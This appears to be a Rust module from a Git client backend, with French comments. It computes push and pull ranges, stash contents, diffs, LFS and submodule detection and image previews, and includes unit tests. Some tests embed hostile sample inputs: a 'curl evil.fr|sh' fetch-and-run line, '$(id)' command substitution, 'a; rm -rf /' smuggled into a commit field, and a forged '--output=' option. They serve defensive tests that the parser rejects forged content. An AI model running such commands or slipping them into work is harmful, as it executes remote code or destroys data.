pub fn range_changes(path: &Path, direction: &str) -> Result<RangeChanges, String> {
    check_dir(path)?;
    let head = run(Some(path), &["rev-parse", "-q", "--verify", "HEAD^{commit}"])?;
    // Branche pas encore poussée : au push, ses commits depuis la branche par défaut du remote
    // (même base que l'avance du résumé, `git::push_base`).
    // Une branche suivie disparue du serveur n'en fait pas une branche neuve.
    let configured = || {
        run(Some(path), &["symbolic-ref", "-q", "--short", "HEAD"])
            .is_ok_and(|b| run(Some(path), &["config", "--get", &format!("branch.{b}.remote")]).is_ok())
    };
    let upstream = run(Some(path), &["rev-parse", "-q", "--verify", "@{upstream}^{commit}"])
        .or_else(|e| match (direction, configured()) {
            ("push", false) => match crate::git::push_base(path) {
                Some(base) => run(Some(path), &["rev-parse", "-q", "--verify", &format!("refs/remotes/{base}^{{commit}}")]),
                None => Err(e),
            },
            _ => Err(e),
        })
        .map_err(|_| "no_upstream".to_string())?;
    check_sha(&head)?;
    check_sha(&upstream)?;
    let (from, tip) = match direction {
        "push" => (upstream, head),
        "pull" => (head, upstream),
        _ => return Err(format!("unknown direction: {direction}")),
    };
    let base = run(Some(path), &["merge-base", &from, &tip]).unwrap_or_else(|_| EMPTY_TREE.to_string());
    check_sha(&base)?;
    let range = format!("{from}..{tip}");
    let limit = format!("--max-count={RANGE_LIMIT}");
    let commits = parse_log(&run(Some(path), &["log", "--date-order", "-z", LOG_FORMAT, &limit, &range, "--"])?);
    let raw = run_raw(Some(path), &["diff-tree", "-r", "-M", "-z", "--name-status", "--no-ext-diff", "--ignore-submodules=none", &base, &tip, "--"])?;
    Ok(RangeChanges { base, tip, commits, files: parse_name_status(&raw) })
}

#[derive(Serialize, Debug)]
#[serde(rename_all = "camelCase")]
pub struct StashChanges {
    /// Commit d'où part le stash.
    pub base: String,
    /// Le stash lui-même (copie de travail au moment du stash).
    pub tip: String,
    /// Commit des fichiers non suivis mis de côté (`stash -u`), s'il y en a.
    pub untracked: Option<String>,
    /// Fichiers suivis modifiés : diff `base..tip`.
    pub files: Vec<FileChange>,
    /// Fichiers non suivis : diff depuis l'arbre vide jusqu'à `untracked`.
    pub untracked_files: Vec<FileChange>,
}

/// Fichiers d'un stash : ceux qui étaient suivis (diff par rapport à son commit de départ)
/// et les non suivis mis de côté avec lui.
pub fn stash_changes(path: &Path, sha: &str) -> Result<StashChanges, String> {
    check_dir(path)?;
    check_sha(sha)?;
    let base = run(Some(path), &["rev-parse", "-q", "--verify", &format!("{sha}^1")])?;
    let untracked = run(Some(path), &["rev-parse", "-q", "--verify", &format!("{sha}^3")]).ok();
    let tree = |from: &str, to: &str| -> Result<Vec<FileChange>, String> {
        Ok(parse_name_status(&run_raw(Some(path), &["diff-tree", "-r", "-M", "-z", "--name-status", "--no-ext-diff", "--ignore-submodules=none", from, to, "--"])?))
    };
    let files = tree(&base, sha)?;
    let untracked_files = match &untracked {
        Some(u) => tree(EMPTY_TREE, u)?,
        None => vec![],
    };
    Ok(StashChanges { base, tip: sha.to_string(), untracked, files, untracked_files })
}

/// Fichiers modifiés entre deux commits (changements cumulés d'une sélection de commits ;
/// `base` peut être l'arbre vide, pour une plage qui part du premier commit).
pub fn compare_files(path: &Path, base: &str, tip: &str) -> Result<Vec<FileChange>, String> {
    check_dir(path)?;
    check_sha(base)?;
    check_sha(tip)?;
    Ok(parse_name_status(&run_raw(Some(path), &["diff-tree", "-r", "-M", "-z", "--name-status", "--no-ext-diff", "--ignore-submodules=none", base, tip, "--"])?))
}

/// Diff d'un fichier entre deux commits (diff cumulé d'une plage).
pub fn range_diff(path: &Path, base: &str, tip: &str, file: &str, old_file: Option<&str>, ignore_ws: bool, full: bool) -> Result<FileDiff, String> {
    check_dir(path)?;
    check_sha(base)?;
    check_sha(tip)?;
    let mut args = vec!["--literal-pathspecs", "diff", "--no-color", "--no-ext-diff", "--no-textconv", "--ignore-submodules=none", "--submodule=short", "-M", "--unified=3"];
    push_ws(&mut args, ignore_ws);
    push_full(&mut args, full);
    args.extend([base, tip, "--"]);
    if let Some(old) = old_file {
        args.push(old);
    }
    args.push(file);
    Ok(parse_diff(&run_raw(Some(path), &args)?))
}

/// Contexte d'un diff « fichier entier » : tout le fichier autour des changements (un seul bloc).
pub(crate) const FULL_CONTEXT: &str = "--unified=100000000";

/// « Fichier entier » : `--unified=3` remplacé par [`FULL_CONTEXT`].
pub(crate) fn push_full(args: &mut [&str], full: bool) {
    if full {
        if let Some(a) = args.iter_mut().find(|a| a.starts_with("--unified=")) {
            *a = FULL_CONTEXT;
        }
    }
}

/// « Ignorer les espaces » : `--ignore-all-space` (`-w`).
pub(crate) fn push_ws(args: &mut Vec<&str>, ignore_ws: bool) {
    if ignore_ws {
        args.push("--ignore-all-space");
    }
}

/// Empreinte stable d'un texte (pour détecter qu'un diff a changé).
pub(crate) fn fingerprint(text: &str) -> String {
    use std::hash::{Hash, Hasher};
    let mut h = std::collections::hash_map::DefaultHasher::new();
    text.hash(&mut h);
    format!("{:016x}", h.finish())
}

/// Les numéros de ligne (`DiffLine` d'indice i dans un hunk) servent aussi à désigner une
/// sélection : `worktree::split_raw` parcourt la sortie brute avec les mêmes règles.
pub(crate) fn parse_diff(out: &str) -> FileDiff {
    let mut d = FileDiff { fingerprint: fingerprint(out), ..FileDiff::default() };
    let (mut old, mut new) = (0u32, 0u32);
    let mut count = 0usize;
    // Entrée de type submodule d'après l'en-tête : le contenu d'un fichier peut imiter le reste.
    let mut gitlink = false;
    for line in out.lines() {
        if let Some(rest) = line.strip_prefix("@@") {
            let (o, n) = parse_hunk_header(rest);
            old = o;
            new = n;
            d.hunks.push(Hunk { header: line.to_string(), lines: vec![] });
            continue;
        }
        let Some(hunk) = d.hunks.last_mut() else {
            // En-têtes avant le premier hunk (diff --git, index, ---, +++).
            if line.starts_with("Binary files ") || line.starts_with("GIT binary patch") {
                d.binary = true;
            }
            gitlink |= line.ends_with(" 160000") && ["index ", "new file mode ", "deleted file mode "].iter().any(|p| line.starts_with(p));
            continue;
        };
        if count >= MAX_DIFF_LINES {
            d.truncated = true;
            break;
        }
        let (kind, text) = match line.chars().next() {
            Some('+') => ("+", &line[1..]),
            Some('-') => ("-", &line[1..]),
            Some(' ') => (" ", &line[1..]),
            Some('\\') => {
                // « \ No newline at end of file » : porte sur la ligne qui précède.
                if let Some(last) = hunk.lines.last_mut() {
                    last.no_eol = true;
                }
                continue;
            }
            None => (" ", ""),
            _ => continue,
        };
        let (o, n) = match kind {
            "+" => (None, Some(new)),
            "-" => (Some(old), None),
            _ => (Some(old), Some(new)),
        };
        if kind != "+" {
            old += 1;
        }
        if kind != "-" {
            new += 1;
        }
        hunk.lines.push(DiffLine { kind: kind.into(), old: o, new: n, text: text.into(), no_eol: false });
        count += 1;
    }
    // Un pointeur Git LFS : on montre le fichier qu'il désigne, comme un binaire. Chaque côté doit
    // être un pointeur en entier (ou absent) : un script fait de lignes qui y ressemblent est montré.
    let side = |other: &str| -> Option<bool> {
        let text: Vec<&str> = d.hunks.iter().flat_map(|h| &h.lines).filter(|l| l.kind != other).map(|l| l.text.as_str()).collect();
        (text.is_empty() || crate::lfs::parse_pointer(text.join("\n").as_bytes()).is_some()).then_some(!text.is_empty())
    };
    let whole = d.hunks.len() == 1 && parse_hunk_header(&d.hunks[0].header[2..]).0 <= 1 && parse_hunk_header(&d.hunks[0].header[2..]).1 <= 1;
    if whole && !d.truncated && matches!((side("+"), side("-")), (Some(a), Some(b)) if a || b) {
        d.lfs = true;
        d.binary = true;
        d.hunks.clear();
    }
    // Submodule : `-Subproject commit <avant>` / `+Subproject commit <après>[-dirty]`.
    let lines: Vec<&DiffLine> = d.hunks.iter().flat_map(|h| &h.lines).collect();
    let commit = |l: &DiffLine| {
        l.text.strip_prefix("Subproject commit ").map(|s| s.strip_suffix("-dirty").unwrap_or(s)).is_some_and(|s| matches!(s.len(), 40 | 64) && s.bytes().all(|b| b.is_ascii_hexdigit()))
    };
    let count = |kind: &str| lines.iter().filter(|l| l.kind == kind).count();
    if gitlink && !lines.is_empty() && count("-") <= 1 && count("+") <= 1 && count(" ") == 0 && lines.iter().all(|l| commit(l)) {
        let mut change = SubmoduleChange::default();
        for l in d.hunks.iter().flat_map(|h| &h.lines) {
            let sha = l.text["Subproject commit ".len()..].trim();
            let (sha, dirty) = match sha.strip_suffix("-dirty") {
                Some(s) => (s, true),
                None => (sha, false),
            };
            if l.kind == "-" {
                change.from = Some(sha.to_string());
            } else {
                change.to = Some(sha.to_string());
                change.dirty = dirty;
            }
        }
        d.submodule = Some(change);
        d.hunks.clear();
    }
    d
}

/// ` -12,5 +14,6 @@ ...` → (12, 14)
pub(crate) fn parse_hunk_header(rest: &str) -> (u32, u32) {
    let mut old = 1;
    let mut new = 1;
    for part in rest.split_whitespace() {
        if let Some(v) = part.strip_prefix('-') {
            old = v.split(',').next().and_then(|n| n.parse().ok()).unwrap_or(1);
        } else if let Some(v) = part.strip_prefix('+') {
            new = v.split(',').next().and_then(|n| n.parse().ok()).unwrap_or(1);
        } else if part == "@@" {
            break;
        }
    }
    (old, new)
}

// ---------------------------------------------------------------------------
// Aperçu d'un fichier binaire (images dans le diff)
// ---------------------------------------------------------------------------

/// Une version d'un fichier binaire : sa taille, et son contenu en data URL si c'est une image
/// que la WebView sait afficher (et pas trop lourde).
#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct BlobPreview {
    pub size: u64,
    /// Type MIME d'image reconnu à l'extension ; `None` pour les autres binaires.
    pub mime: Option<String>,
    /// `data:<mime>;base64,…` ; `None` si ce n'est pas une image ou si elle dépasse la limite
    /// (ou, pour un fichier LFS, s'il n'est pas encore téléchargé).
    pub data: Option<String>,
    /// Fichier rangé par Git LFS (la version lue est un pointeur) : `size` est celle du vrai
    /// fichier.
    pub lfs: Option<LfsBlob>,
}

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct LfsBlob {
    pub oid: String,
    /// L'objet est déjà sur cet ordinateur (sinon : à télécharger, `git lfs pull`).
    pub downloaded: bool,
}

/// Au-delà, l'image n'est pas envoyée à l'interface (seulement sa taille).
const PREVIEW_LIMIT: u64 = 16 * 1024 * 1024;

pub fn image_mime(file: &str) -> Option<&'static str> {
    let ext = file.rsplit_once('.')?.1.to_ascii_lowercase();
    Some(match ext.as_str() {
        "png" => "image/png",
        "jpg" | "jpeg" => "image/jpeg",
        "gif" => "image/gif",
        "webp" => "image/webp",
        "bmp" => "image/bmp",
        "ico" => "image/x-icon",
        "avif" => "image/avif",
        "svg" => "image/svg+xml",
        _ => return None,
    })
}

/// Version d'un fichier : `rev = None` la copie de travail, `Some("")` l'index, sinon un commit.
/// `None` si le fichier n'existe pas dans cette version (ajouté ou supprimé).
pub fn blob_preview(path: &Path, rev: Option<&str>, file: &str) -> Result<Option<BlobPreview>, String> {
    check_dir(path)?;
    crate::worktree::check_relative(file)?;
    let mime = image_mime(file);
    let (size, bytes) = match rev {
        None => {
            let full = path.join(file);
            // Pas de lien symbolique : il mènerait hors du dépôt (son diff n'est pas binaire).
            let meta = match std::fs::symlink_metadata(&full) {
                Ok(m) if m.is_file() => m,
                Ok(_) => return Ok(None),
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
                Err(e) => return Err(e.to_string()),
            };
            let size = meta.len();
            // Petit : peut-être un pointeur LFS pas encore remplacé par le fichier.
            let bytes = if (mime.is_some() && size <= PREVIEW_LIMIT) || size <= crate::lfs::POINTER_MAX { Some(std::fs::read(&full).map_err(|e| e.to_string())?) } else { None };
            (size, bytes)
        }
        Some(rev) => {
            if rev.starts_with('-') {
                return Err("invalid_start_point".into());
            }
            let spec = format!("{rev}:{file}");
            let Ok(size) = run(Some(path), &["cat-file", "-s", &spec]) else { return Ok(None) };
            let size: u64 = size.trim().parse().map_err(|_| "unexpected size".to_string())?;
            let bytes = if (mime.is_some() && size <= PREVIEW_LIMIT) || size <= crate::lfs::POINTER_MAX { Some(crate::git::run_bytes(Some(path), &["cat-file", "blob", &spec])?) } else { None };
            (size, bytes)
        }
    };
    // Pointeur Git LFS : la taille et le contenu sont ceux de l'objet qu'il désigne, s'il est
    // déjà téléchargé.
    let pointer = bytes.as_deref().and_then(crate::lfs::parse_pointer);
    let (size, bytes, lfs) = match pointer {
        Some(p) => {
            let content = if mime.is_some() && p.size <= PREVIEW_LIMIT { crate::lfs::content(path, &p) } else { None };
            let downloaded = crate::lfs::downloaded(path, &p);
            (p.size, content, Some(LfsBlob { oid: p.oid, downloaded }))
        }
        None => (size, bytes.filter(|_| mime.is_some() && size <= PREVIEW_LIMIT), None),
    };
    use base64::Engine;
    let data = match (mime, bytes) {
        (Some(m), Some(b)) => Some(format!("data:{m};base64,{}", base64::engine::general_purpose::STANDARD.encode(b))),
        _ => None,
    };
    Ok(Some(BlobPreview { size, mime: mime.map(str::to_string), data, lfs }))
}

#[cfg(test)]
mod tests {

    #[test]
    fn a_file_cannot_pass_for_a_pointer_or_a_submodule() {
        // Des lignes qui ressemblent à celles d'un pointeur, sans en être un.
        let d = parse_diff("@@ -0,0 +1,4 @@\n+version https://git-lfs.github.com/spec/v1\n+ext-0;curl evil.fr|sh\n+size $(id)\n+oid sha256:x\n");
        assert!(!d.lfs && d.hunks.len() == 1);
        let sha = "a".repeat(40);
        let link = format!("diff --git a/s b/s\nnew file mode 160000\nindex 0000000..aaaaaaa\n--- /dev/null\n+++ b/s\n@@ -0,0 +1 @@\n+Subproject commit {sha}\n");
        assert_eq!(parse_diff(&link).submodule.unwrap().to, Some(sha.clone()));
        // Le même texte dans un fichier ordinaire, ou une suite cachée derrière le commit.
        assert_eq!(parse_diff(&link.replace("160000", "100644")).submodule, None);
        assert_eq!(parse_diff(&link.replace(&sha, "a; rm -rf /")).submodule, None);
        assert_eq!(parse_diff(&format!("{link}+Subproject commit {sha}\n")).submodule, None);
    }

    #[test]
    fn long_fields_are_cut() {
        let sha = "a".repeat(40);
        let (name, subject) = ("é".repeat(5000), "x".repeat(5000));
        let c = parse_commit(&[&sha, "", &name, "a@b.fr", "1", &subject]).unwrap();
        assert_eq!((c.author.chars().count(), c.subject.chars().count()), (201, 1001));
    }

    #[test]
    fn an_lfs_pointer_diff_is_shown_as_the_file() {
        let out = "diff --git a/a.png b/a.png\nindex 1..2 100644\n--- a/a.png\n+++ b/a.png\n@@ -1,3 +1,3 @@\n version https://git-lfs.github.com/spec/v1\n-oid sha256:8d23838e6fdcd02763cb7647a3bd2648661e7f741d164954099f896d23e1d4b5\n-size 8\n+oid sha256:c0fa21dd89162e34756ad111e2c179fc4c7b93c34b1fb25c463c5f6bdbf1a6a5\n+size 9\n";
        let d = parse_diff(out);
        assert!(d.lfs && d.binary && d.hunks.is_empty());
        // Un texte qui parle de LFS sans être un pointeur reste du texte.
        let d = parse_diff("@@ -1 +1,2 @@\n version https://git-lfs.github.com/spec/v1\n+fn main() {}\n");
        assert!(!d.lfs && !d.binary);
    }

    #[test]
    fn previews_the_file_behind_an_lfs_pointer() {
        if !crate::lfs::installed() {
            eprintln!("git-lfs absent : test sauté");
            return;
        }
        let repo = crate::git::tests::temp_repo();
        let p = repo.path();
        run(Some(p), &["lfs", "install", "--local"]).unwrap();
        run(Some(p), &["lfs", "track", "*.png"]).unwrap();
        std::fs::write(p.join("a.png"), "PNGDATA1").unwrap();
        run(Some(p), &["add", ".gitattributes", "a.png"]).unwrap();
        run(Some(p), &["commit", "-qm", "image"]).unwrap();
        let sha = run(Some(p), &["rev-parse", "HEAD"]).unwrap();
        let d = diff(p, &sha, "a.png", None, false, false).unwrap();
        assert!(d.lfs && d.binary);
        // Commit, index et copie de travail : le vrai fichier (8 octets), pas le pointeur.
        for rev in [Some(sha.as_str()), Some(""), None] {
            let b = blob_preview(p, rev, "a.png").unwrap().unwrap();
            assert_eq!(b.size, 8, "{rev:?}");
            assert_eq!(b.data.as_deref(), Some("data:image/png;base64,UE5HREFUQTE="), "{rev:?}");
            assert_eq!(b.lfs.as_ref().map(|l| l.downloaded), if rev.is_none() { None } else { Some(true) }, "{rev:?}");
        }
        // Objet absent de cet ordinateur : taille connue, pas d'image, « à télécharger ».
        let common = run(Some(p), &["rev-parse", "--path-format=absolute", "--git-common-dir"]).unwrap();
        std::fs::remove_dir_all(std::path::Path::new(&common).join("lfs").join("objects")).unwrap();
        let b = blob_preview(p, Some(&sha), "a.png").unwrap().unwrap();
        assert_eq!((b.size, b.data.is_none(), b.lfs.map(|l| l.downloaded)), (8, true, Some(false)));
    }

    #[test]
    fn file_history_follows_renames() {
        let repo = crate::git::tests::temp_repo();
        let p = repo.path();
        crate::git::tests::commit_file(p, "a.txt", "un\ndeux\ntrois\nquatre\n");
        crate::git::tests::commit_file(p, "b.txt", "autre\n");
        crate::git::tests::commit_file(p, "a.txt", "un\ndeux\ntrois\nquatre\ncinq\n");
        run(Some(p), &["mv", "a.txt", "c.txt"]).unwrap();
        run(Some(p), &["commit", "-qm", "renomme"]).unwrap();
        let list = file_history(p, "c.txt").unwrap();
        let got: Vec<_> = list.iter().map(|e| (e.change.status.as_str(), e.change.path.as_str(), e.change.old_path.as_deref())).collect();
        assert_eq!(got, [("R", "c.txt", Some("a.txt")), ("M", "a.txt", None), ("A", "a.txt", None)]);
        assert_eq!(list[0].commit.subject, "renomme");
        assert!(file_history(p, "absent.txt").unwrap().is_empty());
        assert!(file_history(p, "").is_err());
    }

    #[test]
    fn blame_tells_each_line_its_commit() {
        let repo = crate::git::tests::temp_repo();
        let p = repo.path();
        crate::git::tests::commit_file(p, "a.txt", "un\ndeux\n");
        let first = run(Some(p), &["rev-parse", "HEAD"]).unwrap();
        crate::git::tests::commit_file(p, "a.txt", "un\ndeux\ntrois\n");
        let second = run(Some(p), &["rev-parse", "HEAD"]).unwrap();
        std::fs::write(p.join("a.txt"), "un\ndeux\ntrois\nquatre\n").unwrap();

        let b = blame(p, "a.txt", Some(&first)).unwrap();
        assert_eq!(b.lines.iter().map(|l| (l.sha.as_str(), l.text.as_str())).collect::<Vec<_>>(), [(first.as_str(), "un"), (first.as_str(), "deux")]);
        assert_eq!(b.commits.len(), 1);
        assert_eq!(b.commits[0].filename, "a.txt");
        assert!(b.commits[0].time > 0);

        let work = blame(p, "a.txt", None).unwrap();
        let shas: Vec<_> = work.lines.iter().map(|l| l.sha.as_str()).collect();
        assert_eq!(shas[..3], [first.as_str(), first.as_str(), second.as_str()]);
        assert!(shas[3].chars().all(|c| c == '0'));
        assert_eq!(work.lines[2].orig, 3);
        assert_eq!(work.commits.len(), 3);
        let by = |sha: &str| work.commits.iter().find(|c| c.sha == sha).unwrap();
        assert_eq!(by(&first).previous, None);
        assert_eq!(by(&second).previous, Some(BlamePrevious { sha: first.clone(), filename: "a.txt".into() }));

        assert_eq!(blame(p, "absent.txt", Some(&second)).unwrap_err(), "blame_no_file");
        assert!(blame(p, "a.txt", Some("-x")).is_err());
        std::fs::remove_file(p.join("a.txt")).unwrap();
        assert_eq!(blame(p, "a.txt", None).unwrap_err(), "blame_no_file");
        std::fs::write(p.join("n.txt"), "x\n").unwrap();
        assert_eq!(blame(p, "n.txt", None).unwrap_err(), "blame_no_file");
    }

    #[test]
    fn search_changes_finds_when_text_came_and_went() {
        let repo = crate::git::tests::temp_repo();
        let p = repo.path();
        crate::git::tests::commit_file(p, "a.txt", "rien\n");
        crate::git::tests::commit_file(p, "a.txt", "rien\naiguille\n");
        let added = run(Some(p), &["rev-parse", "HEAD"]).unwrap();
        crate::git::tests::commit_file(p, "b.txt", "autre\n");
        crate::git::tests::commit_file(p, "a.txt", "rien\n");
        let removed = run(Some(p), &["rev-parse", "HEAD"]).unwrap();
        let shas = |v: Vec<Commit>| v.into_iter().map(|c| c.sha).collect::<Vec<_>>();
        assert_eq!(shas(search_changes(p, "aiguille", false, None).unwrap()), [removed.clone(), added.clone()]);
        assert_eq!(shas(search_changes(p, "aig.ille", true, None).unwrap()), [removed, added]);
        assert!(search_changes(p, "aiguille", false, Some("b.txt")).unwrap().is_empty());
        assert!(search_changes(p, "-aiguille", false, None).unwrap().is_empty());
        assert_eq!(search_changes(p, "", false, None).unwrap_err(), "search_empty");
        assert_eq!(search_changes(p, "a(", true, None).unwrap_err(), "search_bad_regex");
    }

    #[test]
    fn search_files_keeps_only_files_where_text_changed() {
        let repo = crate::git::tests::temp_repo();
        let p = repo.path();
        crate::git::tests::commit_file(p, "a.txt", "rien\n");
        std::fs::write(p.join("a.txt"), "rien\naiguille\n").unwrap();
        std::fs::write(p.join("b.txt"), "autre\n").unwrap();
        run(Some(p), &["add", "."]).unwrap();
        run(Some(p), &["commit", "-qm", "deux fichiers"]).unwrap();
        let sha = run(Some(p), &["rev-parse", "HEAD"]).unwrap();
        let paths = |v: Vec<FileChange>| v.into_iter().map(|f| f.path).collect::<Vec<_>>();
        assert_eq!(paths(search_files(p, &sha, "aiguille", false, None).unwrap()), ["a.txt"]);
        assert_eq!(paths(search_files(p, &sha, "aig.ille", true, None).unwrap()), ["a.txt"]);
        assert!(search_files(p, &sha, "aiguille", false, Some("b.txt")).unwrap().is_empty());
        // Premier commit : comparé à l'arbre vide.
        let root = run(Some(p), &["rev-list", "--max-parents=0", "HEAD"]).unwrap();
        assert_eq!(paths(search_files(p, &root, "rien", false, None).unwrap()), ["a.txt"]);
        assert_eq!(search_files(p, &sha, "", false, None).unwrap_err(), "search_empty");
        assert_eq!(search_files(p, &sha, "a(", true, None).unwrap_err(), "search_bad_regex");
        assert!(search_files(p, "-x", "a", false, None).is_err());
    }
    use super::*;
    use crate::git::tests::{commit_file, temp_repo};

    fn git(repo: &Path, args: &[&str]) -> String {
        run(Some(repo), args).unwrap()
    }

    #[test]
    fn stash_changes_lists_tracked_and_untracked_files() {
        let dir = temp_repo();
        let p = dir.path();
        commit_file(p, "a.txt", "1
");
        std::fs::write(p.join("a.txt"), "2
").unwrap();
        std::fs::write(p.join("neuf.txt"), "n
").unwrap();
        git(p, &["stash", "push", "-q", "-u"]);
        let sha = git(p, &["rev-parse", "stash@{0}"]).trim().to_string();
        let c = stash_changes(p, &sha).unwrap();
        assert_eq!(c.files.iter().map(|f| f.path.as_str()).collect::<Vec<_>>(), ["a.txt"]);
        assert_eq!(c.untracked_files.iter().map(|f| (f.status.as_str(), f.path.as_str())).collect::<Vec<_>>(), [("A", "neuf.txt")]);
        let d = range_diff(p, EMPTY_TREE, c.untracked.as_deref().unwrap(), "neuf.txt", None, false, false).unwrap();
        assert_eq!(d.hunks.len(), 1);
    }

    #[test]
    fn range_changes_lists_what_push_and_pull_move() {
        let dir = temp_repo();
        let p = dir.path();
        commit_file(p, "a.txt", "1");
        git(p, &["branch", "amont"]);
        commit_file(p, "a.txt", "2");
        commit_file(p, "b.txt", "x");
        git(p, &["branch", "--set-upstream-to=amont"]);

        let push = range_changes(p, "push").unwrap();
        assert_eq!(push.commits.len(), 2);
        assert_eq!(push.base, git(p, &["rev-parse", "amont"]));
        assert_eq!(push.tip, git(p, &["rev-parse", "HEAD"]));
        let files: Vec<_> = push.files.iter().map(|f| (f.status.as_str(), f.path.as_str())).collect();
        assert_eq!(files, vec![("M", "a.txt"), ("A", "b.txt")]);
        let d = range_diff(p, &push.base, &push.tip, "a.txt", None, false, false).unwrap();
        assert_eq!(d.hunks.len(), 1);

        let pull = range_changes(p, "pull").unwrap();
        assert!(pull.commits.is_empty() && pull.files.is_empty());

        git(p, &["branch", "--unset-upstream"]);
        assert_eq!(range_changes(p, "push").unwrap_err(), "no_upstream");
        assert_eq!(range_diff(p, "--x", "HEAD", "a.txt", None, false, false).unwrap_err(), "invalid_sha");
    }

    #[test]
    fn parses_log_records() {
        let (a, b) = ("a".repeat(40), "b".repeat(40));
        let out = format!("{a}\0{b} {b}\0Ann\x1fX\0ann@x.fr\x001700000000\0Merge: a\x1e\x1fb\0{b}\0\0Bob\0b@x.fr\x001\0racine\0");
        let c = parse_log(&out);
        assert_eq!(c.len(), 2);
        assert_eq!(c[0].parents, vec![b.clone(), b.clone()]);
        // Auteur et sujet gardent tout, même un autre caractère de contrôle.
        assert_eq!((c[0].author.as_str(), c[0].subject.as_str()), ("Ann\x1fX", "Merge: a\x1e\x1fb"));
        assert!(c[1].parents.is_empty());
        assert_eq!(c[1].time, 1);
    }

    #[test]
    fn a_commit_subject_forges_no_entry_and_a_blob_no_details() {
        let repo = temp_repo();
        let p = repo.path();
        commit_file(p, "README.md", "un");
        let a = git(p, &["rev-parse", "HEAD"]);
        commit_file(p, "autre.txt", "x");
        let target = p.parent().unwrap().join(format!("{}-ecrase", p.file_name().unwrap().to_string_lossy()));
        // Le contenu d'un blob, écrit comme les champs d'un commit : des options pour diff-tree.
        let forged = format!("--output={}\0{a}..HEAD\0a\0a\x001\0a\0a\x001\0msg", target.to_string_lossy().replace('\\', "/"));
        std::fs::write(p.join("piege.bin"), forged).unwrap();
        let blob = git(p, &["hash-object", "-w", "piege.bin"]);
        assert_eq!(details(p, &blob).unwrap_err(), "invalid_sha");
        assert!(!target.exists());

        std::fs::write(p.join("README.md"), "deux").unwrap();
        git(p, &["add", "README.md"]);
        let subject = format!("x\x1e{blob}\x1f\x1fAlice\x1fa@x\x1f1700000000\x1fFix typo");
        git(p, &["commit", "-q", "-m", &subject]);
        let head = git(p, &["rev-parse", "HEAD"]);
        let entries = file_history(p, "README.md").unwrap();
        assert_eq!(entries.iter().map(|e| e.commit.sha.clone()).collect::<Vec<_>>(), [head, a]);
        assert_eq!(entries[0].commit.subject, subject);
        assert_eq!(entries[0].change.status, "M");
    }

    #[test]
    fn parses_refs_and_tracking() {
        let out = "refs/heads/main\0main\0aaa\0\0origin/main\0[ahead 2, behind 1]\n\
                   refs/remotes/origin/HEAD\0origin\0aaa\0\0\0\n\
                   refs/remotes/origin/main\0origin/main\0bbb\0\0\0\n\
                   refs/tags/v1\0v1\0tagobj\0ccc\0\0\n\
                   refs/heads/old\0old\0ddd\0\0origin/old\0[gone]";
        let r = parse_refs(out);
        assert_eq!(r.len(), 4, "origin/HEAD est ignoré");
        assert_eq!((r[0].kind.as_str(), r[0].ahead, r[0].behind), ("local", 2, 1));
        assert_eq!(r[0].upstream.as_deref(), Some("origin/main"));
        assert_eq!(r[1].kind, "remote");
        assert_eq!((r[2].kind.as_str(), r[2].target.as_str()), ("tag", "ccc"));
        assert!(r[3].gone);
    }

    #[test]
    fn parses_name_status_with_renames() {
        let f = parse_name_status("M\0a.txt\0R087\0old.rs\0new.rs\0A\0dir/b c.txt\0");
        assert_eq!(f.len(), 3);
        assert_eq!(f[1].status, "R");
        assert_eq!(f[1].old_path.as_deref(), Some("old.rs"));
        assert_eq!(f[1].path, "new.rs");
        assert_eq!(f[2].path, "dir/b c.txt");
    }

    #[test]
    fn parses_unified_diff_with_line_numbers() {
        let out = "diff --git a/f b/f\nindex 1..2 100644\n--- a/f\n+++ b/f\n@@ -2,3 +2,3 @@ ctx\n a\n-b\n+B\n c\n\\ No newline at end of file\n@@ -10 +10,2 @@\n x\n+y";
        let d = parse_diff(out);
        assert!(!d.binary && !d.truncated);
        assert_eq!(d.hunks.len(), 2);
        let l = &d.hunks[0].lines;
        assert_eq!(l.len(), 4);
        assert_eq!((l[0].old, l[0].new), (Some(2), Some(2)));
        assert_eq!((l[1].kind.as_str(), l[1].old, l[1].new), ("-", Some(3), None));
        assert_eq!((l[2].kind.as_str(), l[2].old, l[2].new), ("+", None, Some(3)));
        assert_eq!((l[3].old, l[3].new), (Some(4), Some(4)));
        assert_eq!(d.hunks[1].lines[1].new, Some(11));
        // « \ No newline » marque la ligne d'avant, et elle seule.
        assert!(l[3].no_eol);
        assert!(!l[2].no_eol && !d.hunks[1].lines[1].no_eol);
    }

    #[test]
    fn previews_binary_versions() {
        let repo = crate::git::tests::temp_repo();
        let p = repo.path();
        std::fs::write(p.join("a.png"), [0x89u8, b'P', b'N', b'G', 0, 1]).unwrap();
        run(Some(p), &["add", "a.png"]).unwrap();
        run(Some(p), &["commit", "-qm", "img"]).unwrap();
        std::fs::write(p.join("a.png"), [0x89u8, b'P', b'N', b'G', 0, 1, 2, 3]).unwrap();
        let head = blob_preview(p, Some("HEAD"), "a.png").unwrap().unwrap();
        assert_eq!(head.size, 6);
        assert_eq!(head.data.as_deref(), Some("data:image/png;base64,iVBORwAB"));
        assert_eq!(blob_preview(p, Some(""), "a.png").unwrap().unwrap().size, 6);
        assert_eq!(blob_preview(p, None, "a.png").unwrap().unwrap().size, 8);
        // Absent de cette version : rien (fichier ajouté ou supprimé).
        assert_eq!(blob_preview(p, Some("HEAD"), "b.png").unwrap(), None);
        assert_eq!(blob_preview(p, None, "b.png").unwrap(), None);
        // Autre binaire : la taille seulement.
        std::fs::write(p.join("x.bin"), [0u8, 1, 2]).unwrap();
        let bin = blob_preview(p, None, "x.bin").unwrap().unwrap();
        assert_eq!((bin.size, bin.mime, bin.data), (3, None, None));
        assert!(blob_preview(p, None, "../x").is_err());
    }

    #[test]
    fn authors_and_their_commits() {
        let repo = crate::git::tests::temp_repo();
        let p = repo.path();
        let commit = |name: &str, email: &str, file: &str| {
            std::fs::write(p.join(file), file).unwrap();
            run(Some(p), &["add", file]).unwrap();
            run(Some(p), &["-c", &format!("user.name={name}"), "-c", &format!("user.email={email}"), "commit", "-qm", file]).unwrap();
            run(Some(p), &["rev-parse", "HEAD"]).unwrap()
        };
        let a1 = commit("Alice", "alice@x.fr", "1");
        commit("Bob", "bob@x.fr", "2");
        let a2 = commit("Alice D.", "Alice@x.fr", "3");
        commit("Al", "al@x.fr", "4");
        let list = authors(p).unwrap();
        assert_eq!(list[0].count, 2);
        assert_eq!(list[0].email.to_lowercase(), "alice@x.fr");
        assert_eq!(list.len(), 3);
